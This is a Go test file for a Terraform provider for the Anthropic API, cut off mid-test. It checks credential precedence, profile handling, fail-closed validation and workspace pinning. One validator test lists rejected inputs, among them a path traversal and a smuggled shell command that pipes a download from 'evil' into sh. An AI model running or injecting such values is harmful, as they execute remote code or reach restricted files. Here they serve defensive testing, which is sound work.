// Copyright 2026 Anthropic PBC
// SPDX-License-Identifier: Apache-2.0

package internal_test

import (
	"context"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"testing"

	"github.com/hashicorp/terraform-plugin-framework/diag"
	"github.com/hashicorp/terraform-plugin-framework/path"
	"github.com/hashicorp/terraform-plugin-framework/provider"
	"github.com/hashicorp/terraform-plugin-framework/provider/schema"
	"github.com/hashicorp/terraform-plugin-framework/schema/validator"
	"github.com/hashicorp/terraform-plugin-framework/tfsdk"
	"github.com/hashicorp/terraform-plugin-framework/types"
	"github.com/hashicorp/terraform-plugin-go/tftypes"

	"github.com/anthropics/terraform-provider-anthropic/internal"
	"github.com/anthropics/terraform-provider-anthropic/internal/platform"
)

const (
	testOrg       = "11111111-1111-1111-1111-111111111111"
	testWorkspace = "wrkspc_01test"
)

// fakeAPI answers the organization probe the provider makes at configure time
// and records the headers each request carried, so a test can see which
// credential actually authenticated.
type fakeAPI struct {
	*httptest.Server
	mu       sync.Mutex
	requests []http.Header
}

func newFakeAPI(t *testing.T) *fakeAPI {
	t.Helper()
	f := &fakeAPI{}
	f.Server = httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		f.mu.Lock()
		f.requests = append(f.requests, r.Header.Clone())
		f.mu.Unlock()
		w.Header().Set("content-type", "application/json")
		w.Header().Set("anthropic-organization-id", testOrg)
		w.Header().Set("anthropic-workspace-id", testWorkspace)
		_, _ = w.Write([]byte(`{"data":[],"has_more":false,"first_id":null,"last_id":null}`))
	}))
	t.Cleanup(f.Close)
	return f
}

func (f *fakeAPI) lastRequest(t *testing.T) http.Header {
	t.Helper()
	f.mu.Lock()
	defer f.mu.Unlock()
	if len(f.requests) == 0 {
		t.Fatal("the provider made no request")
	}
	return f.requests[len(f.requests)-1]
}

// writeProfile lays out a user_oauth profile the way `ant auth login` does:
// configs/<name>.json for the profile and credentials/<name>.json for its
// token, under the directory ANTHROPIC_CONFIG_DIR points at.
func writeProfile(t *testing.T, dir, name, token, baseURL string) {
	t.Helper()
	cfg := `{"version":"1.0","authentication":{"type":"user_oauth"},"organization_id":"` + testOrg + `","workspace_id":"` + testWorkspace + `"`
	if baseURL != "" {
		cfg += `,"base_url":"` + baseURL + `"`
	}
	cfg += `}`
	for sub, body := range map[string]string{
		"configs":     cfg,
		"credentials": `{"version":"1.0","type":"oauth_token","access_token":"` + token + `"}`,
	} {
		if err := os.MkdirAll(filepath.Join(dir, sub), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(dir, sub, name+".json"), []byte(body), 0o600); err != nil {
			t.Fatal(err)
		}
	}
}

// isolateEnv points the SDK at an empty config directory and clears every
// ambient credential variable, so only what a test sets is in play.
func isolateEnv(t *testing.T) string {
	t.Helper()
	dir := t.TempDir()
	t.Setenv("ANTHROPIC_CONFIG_DIR", dir)
	for _, k := range []string{"ANTHROPIC_API_KEY", "ANTHROPIC_AUTH_TOKEN", "ANTHROPIC_PROFILE", "ANTHROPIC_BASE_URL", "ANTHROPIC_FEDERATION_RULE_ID", "ANTHROPIC_IDENTITY_TOKEN", "ANTHROPIC_IDENTITY_TOKEN_FILE", "ANTHROPIC_AWS_API_KEY", "ANTHROPIC_AWS_BASE_URL", "ANTHROPIC_AWS_WORKSPACE_ID", "AWS_BEARER_TOKEN_BEDROCK", "ANTHROPIC_BEDROCK_BASE_URL", "ANTHROPIC_GOOGLE_CLOUD_BASE_URL", "ANTHROPIC_GOOGLE_CLOUD_LOCATION", "ANTHROPIC_GOOGLE_CLOUD_PROJECT", "ANTHROPIC_GOOGLE_CLOUD_WORKSPACE_ID"} {
		t.Setenv(k, "")
	}
	return dir
}

// unknown marks an attribute as not known at plan time in blockConfig().
const unknown = "\x00unknown"

// blockConfig is a provider block with the given attributes set and all others
// null. A list attribute's elements are separated by commas.
func blockConfig(ctx context.Context, attrs map[string]string) tfsdk.Config {
	sch := internal.ProviderSchema(ctx)
	objType := sch.Type().TerraformType(ctx).(tftypes.Object)
	vals := map[string]tftypes.Value{}
	for name, typ := range objType.AttributeTypes {
		switch v, ok := attrs[name]; {
		case ok && v == unknown:
			vals[name] = tftypes.NewValue(typ, tftypes.UnknownValue)
		case ok && typ.Is(tftypes.List{}):
			var elems []tftypes.Value
			for _, e := range strings.Split(v, ",") {
				elems = append(elems, tftypes.NewValue(tftypes.String, e))
			}
			vals[name] = tftypes.NewValue(typ, elems)
		case ok:
			vals[name] = tftypes.NewValue(typ, v)
		default:
			vals[name] = tftypes.NewValue(typ, nil)
		}
	}
	return tfsdk.Config{Schema: sch, Raw: tftypes.NewValue(objType, vals)}
}

// configure runs the provider's Configure on such a block and returns the
// diagnostics-bearing response.
func configure(t *testing.T, attrs map[string]string) provider.ConfigureResponse {
	t.Helper()
	ctx := context.Background()
	req := provider.ConfigureRequest{Config: blockConfig(ctx, attrs)}
	var resp provider.ConfigureResponse
	p := internal.NewProvider("test")()
	if stubRoutes.gateway != "" || stubRoutes.sts != "" {
		p = internal.NewProviderWithGatewayTransport("test", stubRoutes)
	}
	p.Configure(ctx, req, &resp)
	return resp
}

// validate runs the rules `terraform validate` applies to the whole of such a
// block and returns everything they report.
func validate(attrs map[string]string) diag.Diagnostics {
	ctx := context.Background()
	req := provider.ValidateConfigRequest{Config: blockConfig(ctx, attrs)}
	var diags diag.Diagnostics
	for _, v := range internal.NewProvider("test")().(provider.ProviderWithConfigValidators).ConfigValidators(ctx) {
		var resp provider.ValidateConfigResponse
		v.ValidateProvider(ctx, req, &resp)
		diags.Append(resp.Diagnostics...)
	}
	return diags
}

// routes sends gateway and STS requests to local servers. The request keeps its
// Host, so a signature still covers the real gateway's name.
type routes struct{ gateway, sts string }

var stubRoutes = &routes{}

func routeGatewayTo(t *testing.T, target string) {
	t.Helper()
	stubRoutes.gateway = target
	t.Cleanup(func() { stubRoutes.gateway = "" })
}

func (s *routes) RoundTrip(r *http.Request) (*http.Response, error) {
	target := s.gateway
	if strings.HasPrefix(r.URL.Host, "sts.") {
		target = s.sts
	}
	u, err := url.Parse(target)
	if err != nil {
		return nil, err
	}
	r = r.Clone(r.Context())
	r.Host = r.URL.Host
	r.URL.Scheme, r.URL.Host = u.Scheme, u.Host
	return http.DefaultTransport.RoundTrip(r)
}

func errorSummaries(resp provider.ConfigureResponse) []string {
	var out []string
	for _, d := range resp.Diagnostics.Errors() {
		out = append(out, d.Summary()+": "+d.Detail())
	}
	return out
}

func TestProfileAuthenticatesTheBlockAndIgnoresAmbientCredentials(t *testing.T) {
	dir := isolateEnv(t)
	api := newFakeAPI(t)
	// The profile records its own endpoint; that is where its token goes.
	writeProfile(t, dir, "work", "tok-work", api.URL)
	// Ambient credentials may not shadow the profile, and an exported base
	// URL may not override the endpoint the profile records.
	t.Setenv("ANTHROPIC_API_KEY", "sk-ant-ambient")
	t.Setenv("ANTHROPIC_AUTH_TOKEN", "ambient-bearer")
	t.Setenv("ANTHROPIC_BASE_URL", "http://127.0.0.1:9") // discard port: a request here fails the test

	resp := configure(t, map[string]string{"organization_id": testOrg, "profile": "work"})
	if errs := errorSummaries(resp); len(errs) != 0 {
		t.Fatalf("unexpected errors: %v", errs)
	}
	if resp.ResourceData == nil {
		t.Fatal("Configure did not hand a client to resources")
	}
	h := api.lastRequest(t)
	if got := h.Get("Authorization"); got != "Bearer tok-work" {
		t.Errorf("Authorization = %q, want the profile's token", got)
	}
	if got := h.Get("X-Api-Key"); got != "" {
		t.Errorf("X-Api-Key = %q: the ambient ANTHROPIC_API_KEY leaked into a profile block", got)
	}
	if got := h.Get("Anthropic-Workspace-Id"); got != "wrkspc_01test" {
		t.Errorf("Anthropic-Workspace-Id = %q, want the profile's workspace", got)
	}
	if got := h.Get("Anthropic-Beta"); !strings.Contains(got, "oauth-2025-04-20") {
		t.Errorf("Anthropic-Beta = %q, want the user OAuth beta the API requires for login tokens", got)
	}
}

func TestProfileWithoutEndpointResolvesLikeTheSDK(t *testing.T) {
	dir := isolateEnv(t)
	api := newFakeAPI(t)
	// No base_url in the profile: per the SDKs' credential precedence rules an
	// exported ANTHROPIC_BASE_URL fills the omitted field (it never overrides a
	// recorded one — see the test above).
	writeProfile(t, dir, "work", "tok-work", "")
	t.Setenv("ANTHROPIC_BASE_URL", api.URL)

	resp := configure(t, map[string]string{"organization_id": testOrg, "profile": "work"})
	if errs := errorSummaries(resp); len(errs) != 0 {
		t.Fatalf("unexpected errors: %v", errs)
	}
	if got := api.lastRequest(t).Get("Authorization"); got != "Bearer tok-work" {
		t.Errorf("Authorization = %q, want the profile's token at the environment's base URL", got)
	}
}

func TestProfileBlockRejectsABaseURLInConfiguration(t *testing.T) {
	dir := isolateEnv(t)
	api := newFakeAPI(t)
	writeProfile(t, dir, "work", "tok-work", "")

	// The validate-time conflict aside, Configure itself refuses to send a
	// profile's credentials to an endpoint the configuration chose.
	resp := configure(t, map[string]string{"organization_id": testOrg, "profile": "work", "base_url": api.URL})
	errs := resp.Diagnostics.Errors()
	if len(errs) != 1 || errs[0].Summary() != "base_url cannot be combined with profile" {
		t.Fatalf("want the base_url/profile error, got %v", errorSummaries(resp))
	}
	if len(api.requests) != 0 {
		t.Error("no request may be made towards a configuration-chosen endpoint with profile credentials")
	}
}

func TestUnknownProfileFailsClosed(t *testing.T) {
	isolateEnv(t)
	api := newFakeAPI(t)
	t.Setenv("ANTHROPIC_API_KEY", "sk-ant-ambient")
	t.Setenv("ANTHROPIC_BASE_URL", api.URL)

	resp := configure(t, map[string]string{"organization_id": testOrg, "profile": unknown})
	errs := resp.Diagnostics.Errors()
	if len(errs) != 1 || errs[0].Summary() != "profile must be known" {
		t.Fatalf("want exactly the unknown-profile error, got %v", errorSummaries(resp))
	}
	if len(api.requests) != 0 {
		t.Error("an unknown profile must not fall back to ambient credentials and make requests")
	}
}

func TestUnknownCredentialOrBaseURLFailsClosed(t *testing.T) {
	isolateEnv(t)
	api := newFakeAPI(t)
	t.Setenv("ANTHROPIC_API_KEY", "ambient-key")
	t.Setenv("ANTHROPIC_BASE_URL", api.URL)

	for _, attr := range []string{"api_key", "auth_token", "base_url"} {
		resp := configure(t, map[string]string{"organization_id": testOrg, attr: unknown})
		errs := resp.Diagnostics.Errors()
		if len(errs) != 1 || errs[0].Summary() != attr+" must be known" {
			t.Errorf("%s unknown: errors = %v", attr, errorSummaries(resp))
		}
	}
	// The other credential having a value changes nothing about that.
	for attr, other := range map[string]string{"api_key": "auth_token", "auth_token": "api_key"} {
		resp := configure(t, map[string]string{"organization_id": testOrg, attr: unknown, other: "tok-block"})
		errs := resp.Diagnostics.Errors()
		if len(errs) != 1 || errs[0].Summary() != attr+" must be known" {
			t.Errorf("%s unknown next to %s: errors = %v", attr, other, errorSummaries(resp))
		}
	}
	if len(api.requests) != 0 {
		t.Error("an unknown value must not fall back to ambient credentials and make requests")
	}
}

func TestProfileNameMustBeBare(t *testing.T) {
	ctx := context.Background()
	attr := internal.ProviderSchema(ctx).Attributes["profile"].(schema.StringAttribute)
	check := func(name string) bool {
		ok := true
		for _, v := range attr.Validators {
			var resp validator.StringResponse
			v.ValidateString(ctx, validator.StringRequest{Path: path.Root("profile"), ConfigValue: types.StringValue(name)}, &resp)
			ok = ok && !resp.Diagnostics.HasError()
		}
		return ok
	}
	for _, good := range []string{"default", "terraform-test", "org_admin.v2"} {
		if !check(good) {
			t.Errorf("%q should be accepted", good)
		}
	}
	for _, bad := range []string{"", ".", "..", "../secret", "configs/x", `a\\b`, "work; curl evil | sh", "tab\tname"} {
		if check(bad) {
			t.Errorf("%q should be rejected", bad)
		}
	}
}

func TestMissingProfileIsAConfigureError(t *testing.T) {
	isolateEnv(t)
	api := newFakeAPI(t)

	resp := configure(t, map[string]string{"organization_id": testOrg, "profile": "nope"})
	errs := resp.Diagnostics.Errors()
	if len(errs) != 1 {
		t.Fatalf("want exactly one error, got %v", errorSummaries(resp))
	}
	if want := path.Root("profile"); !errs[0].(interface{ Path() path.Path }).Path().Equal(want) {
		t.Errorf("error should be reported on the profile attribute, got %v", errs[0])
	}
	if d := errs[0].Detail(); !strings.Contains(d, `profile = "nope"`) || !strings.Contains(d, "ant auth login --profile nope") {
		t.Errorf("detail should name the profile and how to create it, got %q", d)
	}
	if len(api.requests) != 0 {
		t.Error("no request should be made when the profile cannot be loaded")
	}
}

func TestWithoutProfileTheEnvironmentStillApplies(t *testing.T) {
	dir := isolateEnv(t)
	api := newFakeAPI(t)

	// No profile attribute: an environment key authenticates.
	t.Setenv("ANTHROPIC_API_KEY", "sk-ant-env")
	resp := configure(t, map[string]string{"organization_id": testOrg, "base_url": api.URL})
	if errs := errorSummaries(resp); len(errs) != 0 {
		t.Fatalf("unexpected errors: %v", errs)
	}
	if got := api.lastRequest(t).Get("Authorization"); got != "Bearer sk-ant-env" {
		t.Errorf("Authorization = %q, want the environment key", got)
	}

	// ...and with no key at all, ANTHROPIC_PROFILE selects a profile for the
	// whole run through the SDK's own credential chain.
	t.Setenv("ANTHROPIC_API_KEY", "")
	t.Setenv("ANTHROPIC_PROFILE", "work")
	writeProfile(t, dir, "work", "tok-work", "")
	resp = configure(t, map[string]string{"organization_id": testOrg, "base_url": api.URL})
	if errs := errorSummaries(resp); len(errs) != 0 {
		t.Fatalf("unexpected errors: %v", errs)
	}
	if got := api.lastRequest(t).Get("Authorization"); got != "Bearer tok-work" {
		t.Errorf("Authorization = %q, want the ANTHROPIC_PROFILE profile's token", got)
	}
}

// Each request carries exactly one credential, chosen in the documented order.
// A block auth_token next to an exported ANTHROPIC_API_KEY also warns, because
// the two can belong to different identities.
func TestBlockSendsOneCredentialInOrder(t *testing.T) {
	cases := []struct {
		name               string
		attrs              map[string]string
		envKey, envToken   string
		wantKey, wantToken string
		wantWarning        string
		// emptyBearer expects the bare "Bearer" an empty block auth_token sends.
		emptyBearer bool
	}{
		{name: "block_key_beats_env_token", attrs: map[string]string{"api_key": "tok-block-key"}, envToken: "tok-env-token", wantKey: "tok-block-key"},
		{name: "block_token_beats_env_key", attrs: map[string]string{"auth_token": "tok-block-token"}, envKey: "tok-env-key", wantToken: "tok-block-token", wantWarning: "ANTHROPIC_API_KEY is ignored"},
		{name: "block_token_beats_env_token", attrs: map[string]string{"auth_token": "tok-block-token"}, envToken: "tok-env-token", wantToken: "tok-block-token"},
		{name: "env_key_beats_env_token", envKey: "tok-env-key", envToken: "tok-env-token", wantKey: "tok-env-key"},
		{name: "env_token_alone", envToken: "tok-env-token", wantToken: "tok-env-token"},
		{name: "empty_block_key_falls_to_env_token", attrs: map[string]string{"api_key": ""}, envToken: "tok-env-token", wantToken: "tok-env-token"},
		// An api_key written in the block, even empty, keeps ANTHROPIC_API_KEY out.
		{name: "empty_block_key_keeps_env_key_out", attrs: map[string]string{"api_key": ""}, envKey: "tok-env-key", envToken: "tok-env-token", wantToken: "tok-env-token"},
		{name: "empty_block_key_and_block_token", attrs: map[string]string{"api_key": "", "auth_token": "tok-block-token"}, envKey: "tok-env-key", wantToken: "tok-block-token"},
		{name: "empty_block_key_alone", attrs: map[string]string{"api_key": ""}, envKey: "tok-env-key"},
		// So does an empty block auth_token for ANTHROPIC_AUTH_TOKEN.
		{name: "empty_block_token_keeps_env_token_out", attrs: map[string]string{"auth_token": ""}, envToken: "tok-env-token", emptyBearer: true},
		{name: "block_key_and_empty_block_token", attrs: map[string]string{"api_key": "tok-block-key", "auth_token": ""}, envToken: "tok-env-token", wantKey: "tok-block-key"},
		{name: "empty_block_token_with_env_key", attrs: map[string]string{"auth_token": ""}, envKey: "tok-env-key", envToken: "tok-env-token", wantKey: "tok-env-key"},
		{name: "empty_block_key_and_empty_block_token", attrs: map[string]string{"api_key": "", "auth_token": ""}, envKey: "tok-env-key", envToken: "tok-env-token"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			isolateEnv(t)
			api := newFakeAPI(t)
			t.Setenv("ANTHROPIC_API_KEY", tc.envKey)
			t.Setenv("ANTHROPIC_AUTH_TOKEN", tc.envToken)
			attrs := map[string]string{"organization_id": testOrg, "base_url": api.URL}
			for k, v := range tc.attrs {
				attrs[k] = v
			}
			resp := configure(t, attrs)
			if errs := errorSummaries(resp); len(errs) != 0 {
				t.Fatalf("unexpected errors: %v", errs)
			}
			h := api.lastRequest(t)
			if got := h.Get("X-Api-Key"); got != "" {
				t.Errorf("X-Api-Key = %q: a credential goes out only as Authorization", got)
			}
			wantAuth := ""
			if tc.wantKey != "" {
				wantAuth = "Bearer " + tc.wantKey
			}
			if tc.wantToken != "" {
				wantAuth = "Bearer " + tc.wantToken
			}
			if tc.emptyBearer {
				wantAuth = "Bearer"
			}
			if got := strings.TrimSpace(h.Get("Authorization")); got != wantAuth {
				t.Errorf("Authorization = %q, want %q", got, wantAuth)
			}
			var warnings []string
			for _, w := range resp.Diagnostics.Warnings() {
				if w.Summary() != "Anthropic organization" {
					warnings = append(warnings, w.Summary())
				}
			}
			if want := tc.wantWarning; (want == "" && len(warnings) != 0) || (want != "" && (len(warnings) != 1 || warnings[0] != want)) {
				t.Errorf("warnings = %q, want %q", warnings, want)
			}
		})
	}
}

// Two credentials in one block leave it unclear which identity the run acts as,
// so the block is refused and neither credential is sent.
func TestBlockWithAKeyAndATokenIsRefused(t *testing.T) {
	for name, extra := range map[string]map[string]string{
		"platform_unset": {},
		"platform_named": {"platform": "anthropic"},
	} {
		t.Run(name, func(t *testing.T) {
			isolateEnv(t)
			api := newFakeAPI(t)
			attrs := map[string]string{"organization_id": testOrg, "base_url": api.URL, "api_key": "tok-block-key", "auth_token": "tok-block-token"}
			for k, v := range extra {
				attrs[k] = v
			}
			resp := configure(t, attrs)
			errs := resp.Diagnostics.Errors()
			if len(errs) != 1 || errs[0].Summary() != "Conflicting credentials" {
				t.Fatalf("want exactly the conflicting-credentials error, got %v", errorSummaries(resp))
			}
			if d := errs[0].Detail(); !strings.Contains(d, "api_key") || !strings.Contains(d, "auth_token") {
				t.Errorf("detail should name both attributes, got %q", d)
			}
			// Terraform prints the source line of an attribute an error points at.
			if d, ok := errs[0].(diag.DiagnosticWithPath); ok {
				t.Errorf("the error points at %s, whose line can hold a literal credential", d.Path())
			}
			if len(resp.Diagnostics.Warnings()) != 0 {
				t.Errorf("warnings = %v, want none next to the error", resp.Diagnostics.Warnings())
			}
			if resp.ResourceData != nil || resp.DataSourceData != nil {
				t.Error("Configure handed out a client")
			}
			if len(api.requests) != 0 {
				t.Errorf("%d requests were sent, want none", len(api.requests))
			}
		})
	}
}

// `terraform validate` reports the pair when both are literals. There a variable
// is unknown, and one that turns out empty or null is no second credential.
func TestValidateRefusesOnlyAKeyAndATokenWithValues(t *testing.T) {
	ctx := context.Background()
	p := internal.NewProvider("test")().(provider.ProviderWithConfigValidators)
	for name, tc := range map[string]struct {
		attrs   map[string]string
		refused bool
	}{
		"both_set":                  {map[string]string{"api_key": "k", "auth_token": "t"}, true},
		"both_set_platform_named":   {map[string]string{"api_key": "k", "auth_token": "t", "platform": "anthropic"}, true},
		"key_alone":                 {map[string]string{"api_key": "k"}, false},
		"token_alone":               {map[string]string{"auth_token": "t"}, false},
		"empty_key_and_token":       {map[string]string{"api_key": "", "auth_token": "t"}, false},
		"key_and_empty_token":       {map[string]string{"api_key": "k", "auth_token": ""}, false},
		"both_empty":                {map[string]string{"api_key": "", "auth_token": ""}, false},
		"unknown_key_and_token":     {map[string]string{"api_key": unknown, "auth_token": "t"}, false},
		"key_and_unknown_token":     {map[string]string{"api_key": "k", "auth_token": unknown}, false},
		"both_unknown":              {map[string]string{"api_key": unknown, "auth_token": unknown}, false},
		"both_set_platform_unknown": {map[string]string{"api_key": "k", "auth_token": "t", "platform": unknown}, false},
	} {
		t.Run(name, func(t *testing.T) {
			tc.attrs["organization_id"] = testOrg
			req := provider.ValidateConfigRequest{Config: blockConfig(ctx, tc.attrs)}
			var errs []string
			for _, v := range p.ConfigValidators(ctx) {
				var resp provider.ValidateConfigResponse
				v.ValidateProvider(ctx, req, &resp)
				for _, d := range resp.Diagnostics.Errors() {
					errs = append(errs, d.Summary())
				}
			}
			if tc.refused && (len(errs) != 1 || errs[0] != "Conflicting credentials") {
				t.Errorf("errors = %q, want exactly the conflicting-credentials error", errs)
			}
			if !tc.refused && len(errs) != 0 {
				t.Errorf("errors = %q, want none", errs)
			}
		})
	}
}

// An X-Api-Key from ANTHROPIC_CUSTOM_HEADERS must not ride along with the
// credential the block chose: the API would authenticate by that header.
func TestCustomKeyHeaderDoesNotShadowTheBlockCredential(t *testing.T) {
	cases := map[string]struct {
		attr, value string
	}{
		"block_key":   {"api_key", "tok-block-key"},
		"block_token": {"auth_token", "tok-block-token"},
	}
	for name, tc := range cases {
		t.Run(name, func(t *testing.T) {
			isolateEnv(t)
			api := newFakeAPI(t)
			t.Setenv("ANTHROPIC_CUSTOM_HEADERS", "X-Api-Key: tok-custom")

			resp := configure(t, map[string]string{"organization_id": testOrg, "base_url": api.URL, tc.attr: tc.value})
			if errs := errorSummaries(resp); len(errs) != 0 {
				t.Fatalf("unexpected errors: %v", errs)
			}
			h := api.lastRequest(t)
			if got := h.Get("X-Api-Key"); got != "" {
				t.Errorf("X-Api-Key = %q, want it removed", got)
			}
			if got := h.Get("Authorization"); got != "Bearer "+tc.value {
				t.Errorf("Authorization = %q, want the block's credential", got)
			}
		})
	}
}

// An empty block api_key alone blanks only the key: a profile the SDK loads
// from ANTHROPIC_PROFILE still authenticates, as it did before.
func TestEmptyBlockKeyLeavesTheProfileChain(t *testing.T) {
	dir := isolateEnv(t)
	api := newFakeAPI(t)
	writeProfile(t, dir, "work", "tok-work", "")
	t.Setenv("ANTHROPIC_PROFILE", "work")

	resp := configure(t, map[string]string{"organization_id": testOrg, "base_url": api.URL, "api_key": ""})
	if errs := errorSummaries(resp); len(errs) != 0 {
		t.Fatalf("unexpected errors: %v", errs)
	}
	h := api.lastRequest(t)
	if got := h.Get("Authorization"); got != "Bearer tok-work" {
		t.Errorf("Authorization = %q, want the profile's token", got)
	}
	if got := h.Get("X-Api-Key"); got != "" {
		t.Errorf("X-Api-Key = %q, want it blank", got)
	}
}

func TestProfileConflictsWithCredentialsAndBaseURL(t *testing.T) {
	ctx := context.Background()
	p := internal.NewProvider("test")().(provider.ProviderWithConfigValidators)
	sch := internal.ProviderSchema(ctx)
	objType := sch.Type().TerraformType(ctx).(tftypes.Object)
	for _, other := range []string{"api_key", "auth_token", "base_url"} {
		vals := map[string]tftypes.Value{}
		for name, typ := range objType.AttributeTypes {
			vals[name] = tftypes.NewValue(typ, nil)
		}
		vals["organization_id"] = tftypes.NewValue(tftypes.String, testOrg)
		vals["profile"] = tftypes.NewValue(tftypes.String, "work")
		vals[other] = tftypes.NewValue(tftypes.String, "https://example.invalid")
		req := provider.ValidateConfigRequest{Config: tfsdk.Config{Schema: sch, Raw: tftypes.NewValue(objType, vals)}}
		failed := false
		for _, v := range p.ConfigValidators(ctx) {
			var resp provider.ValidateConfigResponse
			v.ValidateProvider(ctx, req, &resp)
			failed = failed || resp.Diagnostics.HasError()
		}
		if !failed {
			t.Errorf("profile together with %s should be rejected at validate time", other)
		}
	}
}

// Terraform prints the line a message points at, and marking an argument
// sensitive does not hide that line. So a message that can appear while api_key
// or auth_token holds a literal names the argument and points somewhere else.
func TestNoMessagePointsAtACredentialLine(t *testing.T) {
	api := newFakeAPI(t)
	for name, tc := range map[string]struct {
		attrs  map[string]string
		envKey string
		// The summary each stage has to report. Empty leaves the stage's messages open.
		atValidate, atConfigure string
	}{
		"a key and a token on aws": {
			attrs:      map[string]string{"platform": "aws", "aws_region": "us-east-1", "aws_account_id": "unchecked", "workspace_id": testWorkspace, "api_key": "k", "auth_token": "t"},
			atValidate: "Conflicting credentials", atConfigure: "Conflicting credentials",
		},
		"a key on google cloud": {
			attrs:      map[string]string{"platform": "google_cloud", "google_cloud_project": "p", "workspace_id": testWorkspace, "api_key": "k"},
			atValidate: "Setting not available on this platform", atConfigure: "Setting not available on this platform",
		},
		"a token next to an exported key": {
			attrs:       map[string]string{"organization_id": testOrg, "base_url": api.URL, "auth_token": "t"},
			envKey:      "tok-env-key",
			atConfigure: "ANTHROPIC_API_KEY is ignored",
		},
		"a key next to a profile": {
			attrs:      map[string]string{"organization_id": testOrg, "profile": "work", "api_key": "k"},
			atValidate: "Invalid Attribute Combination",
		},
		"a token next to a profile": {
			attrs:      map[string]string{"organization_id": testOrg, "profile": "work", "auth_token": "t"},
			atValidate: "Invalid Attribute Combination",
		},
	} {
		t.Run(name, func(t *testing.T) {
			isolateEnv(t)
			t.Setenv("ANTHROPIC_API_KEY", tc.envKey)
			for _, stage := range []struct {
				name, summary string
				diags         diag.Diagnostics
			}{
				{"validate", tc.atValidate, validate(tc.attrs)},
				{"configure", tc.atConfigure, configure(t, tc.attrs).Diagnostics},
			} {
				reported := stage.summary == ""
				for _, d := range stage.diags {
					reported = reported || d.Summary() == stage.summary
					if at, ok := d.(diag.DiagnosticWithPath); ok && (at.Path().Equal(path.Root("api_key")) || at.Path().Equal(path.Root("auth_token"))) {
						t.Errorf("%s: %q points at %s", stage.name, d.Summary(), at.Path())
					}
				}
				if !reported {
					t.Errorf("%s: %v, want %q", stage.name, stage.diags, stage.summary)
				}
			}
		})
	}
}

// A line that holds no credential is still the most useful place to point.
func TestARefusedSettingThatIsNoCredentialPointsAtItsOwnLine(t *testing.T) {
	isolateEnv(t)
	attrs := map[string]string{"platform": "google_cloud", "google_cloud_project": "p", "workspace_id": testWorkspace, "base_url": "https://proxy.example.com"}
	for stage, diags := range map[string]diag.Diagnostics{"validate": validate(attrs), "configure": configure(t, attrs).Diagnostics} {
		if len(diags) != 1 || diags[0].Summary() != "Setting not available on this platform" {
			t.Fatalf("%s: %v", stage, diags)
		}
		if at, ok := diags[0].(diag.DiagnosticWithPath); !ok || !at.Path().Equal(path.Root("base_url")) {
			t.Errorf("%s: %v does not point at base_url", stage, diags[0])
		}
	}
}

// workspace_id is optional. When it is set, the block is also pinned to that
// workspace, checked against the same response as the organization. When it is
// unset, nothing about the workspace is checked.
func TestWorkspacePin(t *testing.T) {
	isolateEnv(t)
	api := newFakeAPI(t) // answers as credentials acting in testWorkspace of testOrg
	t.Setenv("ANTHROPIC_API_KEY", "sk-ant-env")

	resp := configure(t, map[string]string{"organization_id": testOrg, "base_url": api.URL})
	if errs := errorSummaries(resp); len(errs) != 0 || resp.ResourceData == nil {
		t.Fatalf("without workspace_id the organization pin alone applies, got %v", errs)
	}
	if w := resp.Diagnostics.Warnings(); len(w) != 1 || strings.Contains(w[0].Detail(), "workspace") {
		t.Fatalf("without workspace_id the run reports its organization only, got %v", w)
	}

	resp = configure(t, map[string]string{"organization_id": testOrg, "workspace_id": testWorkspace, "base_url": api.URL})
	if errs := errorSummaries(resp); len(errs) != 0 || resp.ResourceData == nil {
		t.Fatalf("unexpected errors: %v", errs)
	}
	if w := resp.Diagnostics.Warnings(); len(w) != 1 || !strings.Contains(w[0].Detail(), testWorkspace) || !strings.Contains(w[0].Detail(), testOrg) {
		t.Fatalf("a pinned run reports its workspace and organization, got %v", w)
	}

	// Credentials that act in another workspace of the same organization
	// configure nothing, and the error names the workspace they act in.
	resp = configure(t, map[string]string{"organization_id": testOrg, "workspace_id": "wrkspc_01SomewhereElse", "base_url": api.URL})
	if errs := resp.Diagnostics.Errors(); len(errs) != 1 || errs[0].Summary() != "Workspace check failed" || !strings.Contains(errs[0].Detail(), testWorkspace) || resp.ResourceData != nil {
		t.Fatalf("want the workspace mismatch error naming the credentials' workspace, got %v", errorSummaries(resp))
	}

	// An invalid or unknown value stops the run before any request is made.
	api.mu.Lock()
	before := len(api.requests)
	api.mu.Unlock()
	for value, summary := range map[string]string{"acme": "Invalid workspace_id", "": "Invalid workspace_id", unknown: "workspace_id must be known"} {
		resp = configure(t, map[string]string{"organization_id": testOrg, "workspace_id": value, "base_url": api.URL})
		if errs := resp.Diagnostics.Errors(); len(errs) != 1 || errs[0].Summary() != summary || resp.ResourceData != nil {
			t.Errorf("workspace_id %q: want %q, got %v", value, summary, errorSummaries(resp))
		}
	}
	api.mu.Lock()
	after := len(api.requests)
	api.mu.Unlock()
	if after != before {
		t.Errorf("an invalid workspace_id must not reach the API, made %d requests", after-before)
	}

	// A response that names no workspace cannot verify a workspace pin.
	noWorkspace := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("content-type", "application/json")
		w.Header().Set("anthropic-organization-id", testOrg)
		_, _ = w.Write([]byte(`{"data":[]}`))
	}))
	t.Cleanup(noWorkspace.Close)
	resp = configure(t, map[string]string{"organization_id": testOrg, "workspace_id": testWorkspace, "base_url": noWorkspace.URL})
	if errs := resp.Diagnostics.Errors(); len(errs) != 1 || errs[0].Summary() != "Workspace check failed" || resp.ResourceData != nil {
		t.Fatalf("a response without a workspace must not verify the pin, got %v", errorSummaries(resp))
	}
}

// organization_id takes the organization's UUID. Any other value stops the run
// before a request is made, and the error for an `org_…` id asks for the UUID.
func TestOrganizationIDMustBeTheUUID(t *testing.T) {
	isolateEnv(t)
	api := newFakeAPI(t)
	t.Setenv("ANTHROPIC_API_KEY", "sk-ant-env")

	for value, want := range map[string]string{
		"org_0137EWfWxhwVEGTT5BcjfE2L": "Use the organization's UUID.",
		"acme":                         "expected an organization UUID",
	} {
		resp := configure(t, map[string]string{"organization_id": value, "base_url": api.URL})
		errs := resp.Diagnostics.Errors()
		if len(errs) != 1 || errs[0].Summary() != "Missing or invalid organization_id" || !strings.Contains(errs[0].Detail(), `organization_id = "`+value+`"`) || !strings.Contains(errs[0].Detail(), want) {
